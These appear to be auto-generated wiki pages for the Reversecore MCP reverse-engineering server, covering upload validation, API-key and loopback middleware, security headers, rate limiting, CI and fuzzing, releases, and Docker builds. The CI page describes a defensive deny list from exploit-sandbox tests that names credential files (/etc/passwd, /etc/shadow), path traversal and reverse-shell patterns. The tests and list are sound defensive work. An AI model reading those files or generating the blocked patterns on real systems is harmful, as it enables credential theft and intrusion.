2. **Primary inspection via `python-magic`**: If the optional `python-magic` package is installed, it retrieves the file MIME type via `magic.from_file(file_path, mime=True)` [reversecore_mcp/web/endpoints.py:90](). If the MIME type matches known executable signatures (`application/x-dosexec`, `application/x-executable`, `application/x-elf`, `application/x-mach-binary`) while having a safe extension, the upload is rejected with a `ValueError` [reversecore_mcp/web/endpoints.py:91-101]().
3. **Fallback signature inspection**: If `python-magic` is unavailable, the system reads the first 8 bytes of the file and inspects for known executable headers (`MZ`, `\x7fELF`, Mach-O magic numbers) [reversecore_mcp/web/endpoints.py:59-82]().

```mermaid
graph TD
    UploadReq["Client Upload Request"] --> ReadHeader["Read File Header / MIME"]
    ReadHeader --> MagicCheck{"python-magic available?"}
    MagicCheck -->|Yes| CheckMime["Evaluate MIME Type"]
    MagicCheck -->|No| CheckHeader["Inspect Executable Headers: MZ, ELF, Mach-O"]
    CheckMime --> IsExec{"Is Executable & Safe Ext?"}
    CheckHeader --> IsExec
    IsExec -->|Yes| Reject["Raise ValueError: Security Alert"]
    IsExec -->|No| Accept["Accept and Store in Workspace"]

    style UploadReq fill:none,stroke:#333,stroke-width:2px
    style Reject fill:none,stroke:#333,stroke-width:2px
    style Accept fill:none,stroke:#333,stroke-width:2px
```
*Figure 3: File upload validation data flow and security enforcement.*

Sources: `reversecore_mcp/web/endpoints.py:39-107()`

---

## 4. ASGI Security Middleware and Authentication

HTTP traffic is governed by custom ASGI middleware layers ensuring secure transport, boundary isolation, and credential verification.

### Middleware Stack
1. **`APIKeyAuthMiddleware`**: Enforces API key verification on all non-exempt paths [reversecore_mcp/web/auth.py:12-62]() and `reversecore_mcp/web/middleware.py` [tests/unit/core/test_auth_endpoints.py:14-92](). It extracts credentials from either the `X-API-Key` header or the `Authorization: Bearer <token>` header [reversecore_mcp/web/auth.py:35-41]() and validates them in constant time using `secrets.compare_digest` [reversecore_mcp/web/auth.py:42](). Public paths (`/health`, `/health/live`, `/health/ready`) are explicitly exempt [reversecore_mcp/web/auth.py:25-29]().
2. **`LoopbackOnlyMiddleware`**: Restricts unauthenticated access to loopback clients (`127.0.0.1`, `localhost`, `::1`) [reversecore_mcp/web/middleware.py:53-98](). Containerized deployments binding to `0.0.0.0` without an API key configured are safeguarded against external probing on restricted routes while keeping Kubernetes liveness and readiness probes accessible.
3. **`SecurityHeadersMiddleware`**: Injects defensive HTTP response headers on all outgoing responses [reversecore_mcp/web/middleware.py:17-51]() including `Strict-Transport-Security` (`max-age=31536000; includeSubDomains`), `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`, and `Content-Security-Policy: default-src 'self'`.

Sources: `reversecore_mcp/web/auth.py:1-63()`, `reversecore_mcp/web/middleware.py:1-99()`, `tests/unit/web/test_middleware.py:70-189()`

---

# Page: Authentication and Security Middleware

# Authentication and Security Middleware

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [SECURITY.md](SECURITY.md)
- [reversecore_mcp/tools/__init__.py](reversecore_mcp/tools/__init__.py)
- [reversecore_mcp/tools/malware/__init__.py](reversecore_mcp/tools/malware/__init__.py)
- [reversecore_mcp/web/auth.py](reversecore_mcp/web/auth.py)
- [reversecore_mcp/web/endpoints.py](reversecore_mcp/web/endpoints.py)
- [reversecore_mcp/web/middleware.py](reversecore_mcp/web/middleware.py)
- [tests/unit/ci/conftest.py](tests/unit/ci/conftest.py)
- [tests/unit/core/test_auth_endpoints.py](tests/unit/core/test_auth_endpoints.py)
- [tests/unit/core/test_server_main.py](tests/unit/core/test_server_main.py)
- [tests/unit/web/__init__.py](tests/unit/web/__init__.py)
- [tests/unit/web/test_endpoints.py](tests/unit/web/test_endpoints.py)
- [tests/unit/web/test_middleware.py](tests/unit/web/test_middleware.py)
- [tests/unit/web/test_rate_limiting.py](tests/unit/web/test_rate_limiting.py)

</details>



## Purpose and Scope
This page covers the ASGI security middleware stack and access control layers implemented in `Reversecore MCP`. Designed to secure the HTTP and Server-Sent Events (SSE) transport layers against unauthorized access, traversal attacks, protocol downgrade vulnerabilities, and denial-of-service vectors, the security infrastructure operates as a series of composable middleware components and validation checks. 

The scope includes:
- Global API key verification supporting both custom headers and Bearer tokens via `APIKeyAuthMiddleware` [reversecore_mcp/web/auth.py:12-62]().
- Client IP restriction and loopback enforcement via `LoopbackOnlyMiddleware` [reversecore_mcp/web/middleware.py:53-98]().
- Secure binding fallback mechanisms for containerized environments [tests/unit/core/test_auth_endpoints.py:94-121]().
- HTTP response hardening via `SecurityHeadersMiddleware` [reversecore_mcp/web/middleware.py:17-50]().
- Rate limiting configurations and strict enforcement via `slowapi` [tests/unit/web/test_rate_limiting.py:8-81]().

---

## 1. API Key Authentication (`APIKeyAuthMiddleware`)

The `APIKeyAuthMiddleware` class intercepts incoming HTTP scopes at the ASGI application boundary, ensuring that all non-exempt endpoints require valid cryptographic credentials [reversecore_mcp/web/auth.py:12-62]().

### Implementation Details
When an HTTP request is received, the middleware evaluates the target path:
- **Exempt Paths**: Requests to public health check endpoints (`/health`, `/health/live`, `/health/ready`) bypass authentication entirely [reversecore_mcp/web/auth.py:24-29]().
- **Authenticated Paths**: All other routes require authentication. The middleware inspects headers for either:
  1. `X-API-Key` header [reversecore_mcp/web/auth.py:35-36]().
  2. `Authorization` header containing a `Bearer <token>` schema [reversecore_mcp/web/auth.py:37-40]().

Token comparison is performed using constant-time string comparison (`secrets.compare_digest`) to mitigate timing attacks [reversecore_mcp/web/auth.py:42](). If the token is missing or invalid, the middleware aborts the request pipeline at the ASGI transport level, returning a `403 Forbidden` JSON response without invoking downstream application handlers [reversecore_mcp/web/auth.py:43-60]().

```mermaid
graph TD
    A["HTTP Request"] --> B{"Is scope type == 'http'?"}
    B -- "No" --> C["Pass to self.app"]
    B -- "Yes" --> D{"Is path in exempt_paths?"}
    D -- "Yes (/health, /health/live, /health/ready)" --> C
    D -- "No" --> E["Extract X-API-Key or Bearer Token"]
    E --> F{"Token valid? (secrets.compare_digest)"}
    F -- "Yes" --> C
    F -- "No" --> G["Return 403 Forbidden JSONResponse"]

    classDef default fill:#fff,stroke:#000,stroke-width:1px;
```
*Sources: [reversecore_mcp/web/auth.py:12-62](), [tests/unit/core/test_auth_endpoints.py:14-92]()*

---

## 2. Loopback Isolation and Safe Bind Fallback (`LoopbackOnlyMiddleware`)

When running inside container environments, servers often bind to `0.0.0.0` to permit container orchestration probes to reach health endpoints. `LoopbackOnlyMiddleware` ensures that sensitive operational endpoints remain restricted to local callers when no API key has been explicitly provisioned [reversecore_mcp/web/middleware.py:53-98]().

### Request Filtering Logic
The middleware inspects the client address in the ASGI scope (`scope["client"]`) [reversecore_mcp/web/middleware.py:68-73]():
1. If the request originates from `localhost` or a valid loopback IP address (`ipaddress.ip_address(host).is_loopback`), the request proceeds [reversecore_mcp/web/middleware.py:74-80]().
2. If the request targets a public health path (`/health`, `/health/live`, `/health/ready`), it is permitted regardless of source [reversecore_mcp/web/middleware.py:62]().
3. Otherwise, external callers attempting to access management or tool endpoints without an authenticated context receive a `403 Forbidden` response [reversecore_mcp/web/middleware.py:92-98]().

### Safe Bind Address Fallback
During server initialization, if `MCP_TRANSPORT` is set to `http` or `sse` and no `MCP_API_KEY` is supplied in the environment, the server overrides the bind host from external interfaces (`0.0.0.0`) down to `127.0.0.1` to prevent accidental exposure of unauthenticated binary analysis tools [tests/unit/core/test_auth_endpoints.py:94-121]().

```mermaid
graph TD
    A["Incoming ASGI Scope"] --> B{"Is scope type == 'http'?"}
    B -- "No" --> C["Pass to app"]
    B -- "Yes" --> D{"Path in PUBLIC_PATHS or Client is Loopback?"}
    D -- "Yes" --> C
    D -- "No" --> E["Reject with 403 Forbidden"]

    classDef default fill:#fff,stroke:#000,stroke-width:1px;
```
*Sources: [reversecore_mcp/web/middleware.py:53-98](), [tests/unit/core/test_auth_endpoints.py:94-121]()*

---

## 3. HTTP Security Headers (`SecurityHeadersMiddleware`)

To protect clients interacting with the web transport against common web vectors (such as MIME-sniffing, clickjacking, and cross-site scripting), `SecurityHeadersMiddleware` injects standard security headers into all outgoing HTTP responses [reversecore_mcp/web/middleware.py:17-50]().

### Injected Headers
The middleware wraps the ASGI `send` callable and intercepts `http.response.start` messages to append missing security headers [reversecore_mcp/web/middleware.py:26-48]():
- `strict-transport-security`: `max-age=31536000; includeSubDomains` (Enforces HTTPS) [reversecore_mcp/web/middleware.py:33-39]().
- `x-content-type-options`: `nosniff` (Prevents MIME-type sniffing) [reversecore_mcp/web/middleware.py:40-41]().
- `x-frame-options`: `DENY` (Protects against clickjacking) [reversecore_mcp/web/middleware.py:42-43]().
- `content-security-policy`: `default-src 'self'` (Restricts resource loading domains) [reversecore_mcp/web/middleware.py:44-45]().

```mermaid
graph TD
    A["HTTP Response Start"] --> B["Inspect Existing Headers"]
    B --> C{"Header Present?"}
    C -- "No" --> D["Inject HSTS, X-Content-Type-Options, X-Frame-Options, CSP"]
    C -- "Yes" --> E["Preserve Original Header"]
    D --> F["Transmit Response to Client"]
    E --> F

    classDef default fill:#fff,stroke:#000,stroke-width:1px;
```
*Sources: [reversecore_mcp/web/middleware.py:17-50]()*

---

## 4. Upload Size and Request Limits

Binary analysis workflows frequently involve processing large binaries, firmware images, and core dumps. To mitigate denial-of-service risks via memory exhaustion or disk filling during ingestion, the HTTP layer enforces strict upload constraints:

- **Maximum Upload Size**: Governed by configuration (`max_upload_size`), capping individual multipart upload payloads [tests/unit/web/test_endpoints.py:34]().
- **Magic Number Validation**: Uploaded files undergo content inspection via `python-magic` or fallback signature checks (`_validate_file_magic`) in `reversecore_mcp/web/endpoints.py` to prevent executable binaries from being disguised with safe extensions (e.g., `.txt`, `.pdf`) [reversecore_mcp/web/endpoints.py:39-107]().

---

## 5. Rate Limiting Subsystem (`slowapi`)

The HTTP transport integrates `slowapi` to provide configurable rate limiting per client IP address.

### Configuration and Enforcement
- **Default Threshold**: Rate limiting defaults to `60` requests per minute (`rate_limit = 60`) [tests/unit/web/test_rate_limiting.py:9-14]().
- **Environment Overrides**: Administrators can tune this threshold using the `REVERSECORE_RATE_LIMIT` environment variable [tests/unit/web/test_rate_limiting.py:16-22]().
- **Validation Bounds**: Pydantic configuration validation enforces strict numerical boundaries, restricting rate limits between `1` and `1000` requests per minute [tests/unit/web/test_rate_limiting.py:24-53]().
- **Strict Mode**: The `REVERSECORE_RATE_LIMIT_STRICT` flag enables hardened enforcement profiles across all routed endpoints [tests/unit/web/test_rate_limiting.py:67-81]().

```mermaid
graph TD
    A["Settings Initialization"] --> B{"Read REVERSECORE_RATE_LIMIT"}
    B --> C{"Validate Bounds: 1 <= val <= 1000"}
    C -- "Valid" --> D["Configure slowapi Limiter"]
    C -- "Invalid" --> E["Raise Pydantic ValidationError"]

    classDef default fill:#fff,stroke:#000,stroke-width:1px;
```
*Sources: [tests/unit/web/test_rate_limiting.py:8-81]()*

---

## Summary of Code Entities

The following components implement the authentication and security middleware stack:

| Component | Code Entity | File Path |
| :--- | :--- | :--- |
| API Key Authentication | `APIKeyAuthMiddleware` | `[reversecore_mcp/web/auth.py:12-62]()` |
| Loopback Isolation | `LoopbackOnlyMiddleware` | `[reversecore_mcp/web/middleware.py:53-98]()` |
| Security Headers | `SecurityHeadersMiddleware` | `[reversecore_mcp/web/middleware.py:17-50]()` |
| Upload Validation | `_validate_file_magic` | `[reversecore_mcp/web/endpoints.py:39-107]()` |
| Rate Limit Settings | `Settings.rate_limit` | `[tests/unit/web/test_rate_limiting.py:8-64]()` |

*Sources: [reversecore_mcp/web/auth.py:12-62](), [reversecore_mcp/web/middleware.py:17-98](), [reversecore_mcp/web/endpoints.py:39-107](), [tests/unit/web/test_rate_limiting.py:8-64]*

---

# Page: CI/CD, Docker, and Release Pipeline

# CI/CD, Docker, and Release Pipeline

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.dockerignore](.dockerignore)
- [.github/dependabot.yml](.github/dependabot.yml)
- [.github/workflows/compose-validation.yml](.github/workflows/compose-validation.yml)
- [.github/workflows/main.yml](.github/workflows/main.yml)
- [.github/workflows/nightly-fuzz.yml](.github/workflows/nightly-fuzz.yml)
- [.github/workflows/pages.yml](.github/workflows/pages.yml)
- [.github/workflows/release-metadata.yml](.github/workflows/release-metadata.yml)
- [.github/workflows/release.yml](.github/workflows/release.yml)
- [.github/workflows/scorecard.yml](.github/workflows/scorecard.yml)
- [.github/workflows/strict-e2e.yml](.github/workflows/strict-e2e.yml)
- [Dockerfile](Dockerfile)
- [Dockerfile.base](Dockerfile.base)
- [scripts/smoke_test.py](scripts/smoke_test.py)
- [tests/security/__init__.py](tests/security/__init__.py)
- [tests/security/test_exploit_sandbox.py](tests/security/test_exploit_sandbox.py)

</details>



## Purpose and Scope

This page provides a high-level overview of the continuous integration (CI), containerization architecture, and automated release pipeline for the Reversecore MCP project. The infrastructure ensures that every commit, pull request, and release meets strict security boundaries, API hygiene standards, and cross-platform compatibility requirements before deployment to production registries.

For full technical details, consult the child pages:
- **CI Pipeline:** [CI Pipeline — Linting, Testing, and Security Scanning](#7.1)
- **Docker Architecture:** [Docker Architecture — Base Image, Runtime Container, and Compose](#7.2)
- **Release Process:** [Release Process — PyPI, OCI, MCP Registry, and Supply Chain Security](#7.3)

Sources: [.github/workflows/main.yml:1-32](), [Dockerfile:1-35]()

---

## High-Level CI/CD Workflow Architecture

The CI/CD pipeline is orchestrated via GitHub Actions workflows [.github/workflows/main.yml:1-183](), [.github/workflows/release.yml:1-201](), and [.github/workflows/strict-e2e.yml:1-43](). It divides verification into parallel safety gates, multi-version unit tests, secure container image builds, and automated cryptographic signing during releases.

Diagram: CI/CD Pipeline Execution Topology
```mermaid
graph TD
    PR["Pull Request / Push"] --> Lint["lint-and-security job"]
    PR --> Unit["unit-and-integration-tests job"]
    PR --> StrictE2E["strict-e2e job"]
    
    Lint -->|Ruff, Mypy, Bandit, Gitleaks| Gate1[Pass]
    Unit -->|Pytest, Coverage| Gate2[Pass]
    StrictE2E -->|Docker Compose, Smoke Tests| Gate3[Pass]
    
    Gate1 & Gate2 & Gate3 --> Release["Tag Push (v*.*.*)"]
    Release --> Build["build job (Twine & SBOM)"]
    Build --> PubPyPI["publish-pypi job"]
    Build --> PubOCI["publish-oci job"]
    Build --> PubMCP["publish-mcp-registry job"]
```
Sources: [.github/workflows/main.yml:36-140](), [.github/workflows/release.yml:20-192]()

---

## 7.1 CI Pipeline — Linting, Testing, and Security Scanning

The continuous integration pipeline (`lint-and-security`) runs fast parallel validation checks on every push and pull request [.github/workflows/main.yml:36-112](). It executes static analysis via `ruff` [.github/workflows/main.yml:71-75](), type checking via `mypy` [.github/workflows/main.yml:77-78](), and vulnerability scans via `pip-audit` [.github/workflows/main.yml:109-110]() and `bandit` [.github/workflows/main.yml:106-107](). Furthermore, custom repository hygiene scripts ensure API schema compatibility and metadata synchronization.

For detailed information regarding test matrix configurations, CodeQL integration, the exploit safety gate, ClusterFuzzLite, and nightly deep fuzzing via Hypothesis [.github/workflows/nightly-fuzz.yml:1-51](), see [CI Pipeline — Linting, Testing, and Security Scanning](#7.1).

Sources: [.github/workflows/main.yml:36-112](), [.github/workflows/nightly-fuzz.yml:43-51]()

---

## 7.2 Docker Architecture — Base Image, Runtime Container, and Compose

Containerization is split between a heavy, rarely changing base image (`Dockerfile.base`) and a lightweight application container (`Dockerfile`) [.github/Dockerfile:1-27](). `Dockerfile.base` compiles native dependencies from source—including YARA [Dockerfile.base:69-83](), radare2 [Dockerfile.base:88-101](), and r2ghidra [Dockerfile.base:106-119]()—to guarantee Debian Bookworm compatibility and eliminate runtime toolchain bloat.

Diagram: Docker Multi-Stage Build Architecture
```mermaid
graph LR
    Toolchain["compiler-toolchain stage"] --> Yara["compiler-yara stage"]
    Toolchain --> R2["compiler-r2 stage"]
    Toolchain --> Pip["compiler-pip stage"]
    R2 --> R2Ghidra["compiler-r2ghidra stage"]
    
    Yara & R2Ghidra & Pip --> BaseImage["base stage (Dockerfile.base)"]
    BaseImage --> AppContainer["runtime stage (Dockerfile)"]
    AppContainer --> SmokeTest["scripts/smoke_test.py"]
```
Sources: [Dockerfile.base:25-146](), [Dockerfile:23-27](), [scripts/smoke_test.py:1-37]()

For full details on the multi-stage compiler topology, `docker-compose.yml` profiles for `x86` and `arm64`, and 26-layer smoke test validation [scripts/smoke_test.py:3-34](), see [Docker Architecture — Base Image, Runtime Container, and Compose](#7.2).

Sources: [Dockerfile.base:1-230](), [Dockerfile:1-72](), [scripts/smoke_test.py:1-34]()

---

## 7.3 Release Process — PyPI, OCI, MCP Registry, and Supply Chain Security

The release workflow is triggered exclusively by semver version tags (`v*.*.*`) pushed to the `main` branch [.github/workflows/release.yml:3-7](). It builds Python wheel and source distributions [.github/workflows/release.yml:52-54](), publishes packages to PyPI via Trusted Publishing with build attestations [.github/workflows/release.yml:86-108](), builds multi-architecture OCI images (`linux/amd64`, `linux/arm64`) pushed to `ghcr.io` [.github/workflows/release.yml:149-164](), and registers server metadata with the official MCP Registry [.github/workflows/release.yml:165-201](). Supply chain integrity is maintained through CycloneDX/SPDX SBOM generation [.github/workflows/release.yml:66-85]() and provenance attestation.

For complete coverage of the release steps, tag verification scripts, keyless signing, and registry validation, see [Release Process — PyPI, OCI, MCP Registry, and Supply Chain Security](#7.3).

Sources: [.github/workflows/release.yml:1-201]()

---

# Page: CI Pipeline — Linting, Testing, and Security Scanning

# CI Pipeline — Linting, Testing, and Security Scanning

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.clusterfuzzlite/Dockerfile](.clusterfuzzlite/Dockerfile)
- [.clusterfuzzlite/build.sh](.clusterfuzzlite/build.sh)
- [.clusterfuzzlite/fuzzers/json_utils_fuzzer.py](.clusterfuzzlite/fuzzers/json_utils_fuzzer.py)
- [.clusterfuzzlite/project.yaml](.clusterfuzzlite/project.yaml)
- [.dockerignore](.dockerignore)
- [.github/dependabot.yml](.github/dependabot.yml)
- [.github/workflows/clusterfuzzlite.yml](.github/workflows/clusterfuzzlite.yml)
- [.github/workflows/compose-validation.yml](.github/workflows/compose-validation.yml)
- [.github/workflows/main.yml](.github/workflows/main.yml)
- [.github/workflows/nightly-fuzz.yml](.github/workflows/nightly-fuzz.yml)
- [.github/workflows/pages.yml](.github/workflows/pages.yml)
- [.github/workflows/release-metadata.yml](.github/workflows/release-metadata.yml)
- [.github/workflows/release.yml](.github/workflows/release.yml)
- [.github/workflows/scorecard.yml](.github/workflows/scorecard.yml)
- [.github/workflows/strict-e2e.yml](.github/workflows/strict-e2e.yml)
- [Dockerfile](Dockerfile)
- [Dockerfile.base](Dockerfile.base)
- [scripts/smoke_test.py](scripts/smoke_test.py)
- [tests/security/__init__.py](tests/security/__init__.py)
- [tests/security/test_exploit_sandbox.py](tests/security/test_exploit_sandbox.py)

</details>



## Purpose and Scope

This page covers the continuous integration (CI), testing, and security scanning infrastructure for the `Reversecore_MCP` project. The CI pipeline enforces rigorous quality gates, static application security testing (SAST), dependency auditing, container linting, and multi-version test execution across the GitHub Actions platform `.github/workflows/main.yml:1-137`. The primary objective is to maintain absolute workspace isolation, type safety, tool hygiene, and supply-chain security before any code reaches production or release branches.

---

## 1. Main CI Workflow & Lint-and-Security Gate

The core validation engine executes as the `lint-and-security` job within the main GitHub Actions workflow `.github/workflows/main.yml:36-137`. This job runs on `ubuntu-latest` and executes a series of parallel and sequential checks designed to catch style violations, security regressions, and schema drift.

```mermaid
graph TD
    subgraph "CI Pipeline Execution Flow"
        A["WorkflowTrigger"] --> B["lint-and-security"]
        B --> C["DependencyReview"]
        B --> D["GitleaksSecretScanner"]
        B --> E["HadolintDockerfileLinter"]
        B --> F["RuffCheckAndFormat"]
        B --> G["MypyTypeCheck"]
        B --> H["CustomHygieneScripts"]
        B --> I["BanditAndPipAudit"]
        H --> J["check_api_schema.py"]
        H --> K["check_action_pinning.py"]
        H --> L["check_tool_hygiene.py"]
        H --> M["benchmark_profiles.py"]
        I --> N["tests/security/"]
    end
```
*Sources: [.github/workflows/main.yml:36-137]()*

### Key Linting and Scanning Stages

1. **Dependency Review & Secret Scanning**: 
   - Uses `actions/dependency-review-action` on pull requests to catch vulnerable dependencies [.github/workflows/main.yml:47-49]().
   - Uses `gitleaks/gitleaks-action` to scan for accidentally committed secrets or private keys [.github/workflows/main.yml:51-54]().
2. **Container & Action Linters**:
   - `hadolint/hadolint-action` lints the root `Dockerfile` against best practices and security warnings [.github/workflows/main.yml:56-61]().
   - `actionlint` ensures GitHub Actions workflow files are syntactically valid and free of common pitfalls [.github/workflows/main.yml:94-102]().
   - `ShellCheck` verifies all shell scripts in the `scripts/` directory [.github/workflows/main.yml:103-104]().
3. **Python Quality and Type Checking**:
   - `Ruff` performs static linting (`ruff check`) and formatting validation (`ruff format --check`) across source, test, and script directories [.github/workflows/main.yml:71-75]().
   - `Mypy` enforces static type annotations across `reversecore_mcp/` [.github/workflows/main.yml:77-78]().
4. **Custom Hygiene and Schema Checks**:
   - `scripts/check_api_schema.py`: Validates Model Context Protocol (MCP) schema compatibility [.github/workflows/main.yml:80-81]().
   - `scripts/check_action_pinning.py`: Asserts that all GitHub Actions use immutable SHA hashes rather than floating tags [.github/workflows/main.yml:83-84]().
   - `scripts/check_tool_hygiene.py`: Verifies tool registration rules, decorators, and resource contracts [.github/workflows/main.yml:86-88]().
   - `scripts/generate_tool_catalog.py --check` and `scripts/benchmark_profiles.py --check`: Prevents tool catalog and profile performance regression drift [.github/workflows/main.yml:90-93]().
5. **Security Scanning & Boundary Tests**:
   - `Bandit` runs static security analysis against `reversecore_mcp/` using rules configured in `pyproject.toml` [.github/workflows/main.yml:106-107]().
   - `pip-audit` inspects installed dependencies for known Common Vulnerabilities and Exposures (CVEs) [.github/workflows/main.yml:109-110]().
   - `pytest tests/security/ -m security -v`: Executes security regression boundary tests with isolated workspace environment variables (`REVERSECORE_WORKSPACE`, `REVERSECORE_READ_DIRS`) [.github/workflows/main.yml:113-125]().

Sources: [.github/workflows/main.yml:36-137]()

---

## 2. Unit, Integration, and Matrix Testing

The test execution suite runs across a Python version matrix (`3.10`, `3.11`, `3.12`) to ensure absolute platform compatibility [.github/workflows/main.yml:138-183]().

```mermaid
graph TD
    subgraph "Test Matrix Execution"
        M["MatrixStrategy"] --> P1["Python 3.10"]
        M --> P2["Python 3.11"]
        M --> P3["Python 3.12"]
        P1 --> SYS["SystemDeps: radare2, yara, binwalk, sleuthkit"]
        P2 --> SYS
        P3 --> SYS
        SYS --> PIP["pip install --require-hashes -r requirements.txt"]
        PIP --> PT["pytest tests/unit/ --cov=reversecore_mcp"]
    end
```
*Sources: [.github/workflows/main.yml:138-183]()*

### Execution Environment and Coverage

- **System Packages**: Runners install native analysis tooling (`radare2`, `yara`, `libyara-dev`, `binutils`, `binwalk`, `build-essential`, `nasm`, `sleuthkit`) required by underlying tool wrappers [.github/workflows/main.yml:153-159]().
- **Dependency Isolation**: Python packages are installed strictly from `requirements.txt` using hash verification (`--require-hashes`) [.github/workflows/main.yml:167]().
- **Coverage Collection**: Unit tests run via `pytest`, generating XML and terminal coverage reports targeting the `reversecore_mcp` package [.github/workflows/main.yml:174-183]().

Sources: [.github/workflows/main.yml:138-183]()

---

## 3. Exploit Safety Gate and Security Boundary Testing

The autonomous exploit and ROP generation pipeline is governed by strict security boundary tests located in `tests/security/test_exploit_sandbox.py` [tests/security/test_exploit_sandbox.py:1-22](). These tests run both locally and inside hardened CI containers to guarantee that powerful security tools cannot be abused for unauthorized system access.

### Verified Safety Properties

1. **Workspace Isolation**: Tools such as `generate_poc_exploit`, `build_rop_chain`, and `autonomous_vuln_hunt` strictly reject paths outside the designated workspace (e.g., `/etc/passwd`, `/etc/shadow`, path traversal sequences like `../`, and escaping symlinks) [tests/security/test_exploit_sandbox.py:55-166]().
2. **Generated Script Safety**: Proof-of-concept (PoC) templates are validated against dangerous patterns that could facilitate reverse shells or data exfiltration [tests/security/test_exploit_sandbox.py:8-12]().
3. **Graceful Dependency Handling**: When optional reverse-engineering dependencies (such as `pwntools` or `ROPgadget`) are missing, tools return a structured `ToolResult(error)` rather than raising unhandled exceptions [tests/security/test_exploit_sandbox.py:13-16]().
4. **Resource Bounds**: Automated vulnerability hunters respect `max_functions` limits and enforce hard timeouts per function analysis [tests/security/test_exploit_sandbox.py:17-21]().

Sources: [tests/security/test_exploit_sandbox.py:1-167]()

---

## 4. Nightly Deep Fuzzing and ClusterFuzzLite

To discover edge-case panics, memory corruptions, and serialization flaws, the CI infrastructure incorporates two continuous fuzzing pipelines:

### Hypothesis Nightly DAST Fuzzing
Triggered via schedule (`0 0 * * *`) in `.github/workflows/nightly-fuzz.yml:1-52`, the nightly deep fuzzing job runs property-based testing using the `nightly` Hypothesis profile [.github/workflows/nightly-fuzz.yml:43-51](). It subjects core binary parsers, AST scanners, and tool input validators to randomized, stress-tested input permutations.

### ClusterFuzzLite Integration
The repository integrates ClusterFuzzLite for continuous fuzzing of data-handling routines (such as JSON utility parsers and protocol message handlers) [.clusterfuzzlite/fuzzers/json_utils_fuzzer.py](). Fuzz targets run inside containerized engines (`.clusterfuzzlite/Dockerfile`) orchestrated by `.github/workflows/clusterfuzzlite.yml`, ensuring memory-safety regression coverage.

```mermaid
graph TD
    subgraph "Security Defense-in-Depth Space"
        SC["OpenSSF Scorecard\n.github/workflows/scorecard.yml"] --> SAIF["results.sarif"]
        SAIF --> GH["GitHub Code Scanning Dashboard"]
        GTL["Gitleaks Action\n.github/workflows/main.yml"] --> SEC["Secret Leakage Prevention"]
        BND["Bandit SAST\nreversecore_mcp/"] --> SEC
        PA["pip-audit\nrequirements.txt"] --> CVE["Vulnerability Scanning"]
        DEP["Dependabot\n.github/dependabot.yml"] --> UPD["Automated Lockfile Guard"]
    end
```
*Sources: [.github/workflows/scorecard.yml:1-70](), [.github/workflows/main.yml:36-111](), [.github/dependabot.yml:1-37]()*

Sources: [.github/workflows/nightly-fuzz.yml:1-51](), [.github/workflows/scorecard.yml:1-70](), [.github/dependabot.yml:1-37]()

---

## 5. OpenSSF Scorecard and Dependabot Configuration

### OpenSSF Scorecard
The OpenSSF Scorecard workflow (.github/workflows/scorecard.yml:1-71) runs weekly and on every push to `main` [.github/workflows/scorecard.yml:3-10](). It evaluates security postures across branch protection, signed commits, vulnerability reporting, and dependency pinning, uploading results in SARIF format to GitHub's code scanning dashboard [.github/workflows/scorecard.yml:36-70]().

### Dependabot Configuration
Dependabot (`.github/dependabot.yml:1-38`) automates dependency updates across three ecosystems:
- **`pip`**: Runs weekly [.github/dependabot.yml:7-10](). Automated PRs for `requirements.txt` are constrained with `open-pull-requests-limit: 0` because lockfiles must be compiled deterministically via `scripts/compile-requirements.sh` to preserve binary ABI compatibility with packages like `angr` and `capstone` [.github/dependabot.yml:3-6](). Major updates to `fastmcp` and `capstone` are ignored to prevent breaking API and ABI changes [.github/dependabot.yml:12-17]().
- **`docker`**: Monitors base image updates weekly with a pull request limit of 5 [.github/dependabot.yml:19-27]().
- **`github-actions`**: Groups and updates all action references weekly [.github/dependabot.yml:28-37]().

Sources: [.github/workflows/scorecard.yml:1-70](), [.github/dependabot.yml:1-37]()

---

# Page: Docker Architecture — Base Image, Runtime Container, and Compose

# Docker Architecture — Base Image, Runtime Container, and Compose

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.dockerignore](.dockerignore)
- [.github/workflows/main.yml](.github/workflows/main.yml)
- [Dockerfile](Dockerfile)
- [Dockerfile.base](Dockerfile.base)
- [artifacts/benchmarks/benchmark_report.json](artifacts/benchmarks/benchmark_report.json)
- [artifacts/benchmarks/comprehensive_benchmark.json](artifacts/benchmarks/comprehensive_benchmark.json)
- [artifacts/extended_analysis/extended_analysis_report.json](artifacts/extended_analysis/extended_analysis_report.json)
- [artifacts/firmware_analysis/binwalk_report.json](artifacts/firmware_analysis/binwalk_report.json)
- [artifacts/parallel_analysis/parallel_analysis_report.json](artifacts/parallel_analysis/parallel_analysis_report.json)
- [artifacts/yara_scan_report.json](artifacts/yara_scan_report.json)
- [docker-compose.yml](docker-compose.yml)
- [scripts/check-docker-requirements-sync.sh](scripts/check-docker-requirements-sync.sh)
- [scripts/run-docker.sh](scripts/run-docker.sh)
- [scripts/smoke_test.py](scripts/smoke_test.py)
- [scripts/test-container-resilience.py](scripts/test-container-resilience.py)
- [scripts/test-dashboard.py](scripts/test-dashboard.py)
- [scripts/test-e2e-upload-analyze.py](scripts/test-e2e-upload-analyze.py)
- [scripts/test-mcp-docker-tools.py](scripts/test-mcp-docker-tools.py)
- [scripts/test-yara-rules.py](scripts/test-yara-rules.py)
- [tests/fixtures/workspace/binaries/pe/PE_BINARIES_INFO.json](tests/fixtures/workspace/binaries/pe/PE_BINARIES_INFO.json)
- [tests/security/__init__.py](tests/security/__init__.py)
- [tests/security/test_exploit_sandbox.py](tests/security/test_exploit_sandbox.py)

</details>



## Purpose and Scope
This section covers the containerization infrastructure of Reversecore MCP, detailing the multi-stage compilation strategy used in `Dockerfile.base`, the lightweight production-ready runtime packaging in `Dockerfile`, multi-architecture service orchestration via `docker-compose.yml` profiles, and strict container validation through `smoke_test.py` and end-to-end integration test scripts.

Sources: [Dockerfile.base:1-230](), [Dockerfile:1-72](), [docker-compose.yml:1-100](), [scripts/smoke_test.py:1-37]()

---

## 1. Multi-Stage Base Image Architecture (`Dockerfile.base`)

Building binary reverse-engineering tools from source (such as `radare2`, `r2ghidra`, and `YARA`) requires a heavy compiler toolchain (`gcc`, `g++`, `clang`, `cmake`, `automake`, `bison`, `flex`). To prevent these build dependencies and toolchain artifacts from bloating production images, Reversecore MCP utilizes a multi-stage Docker build pipeline in `Dockerfile.base`.

The build architecture leverages BuildKit parallelism to compile independent tool streams simultaneously:
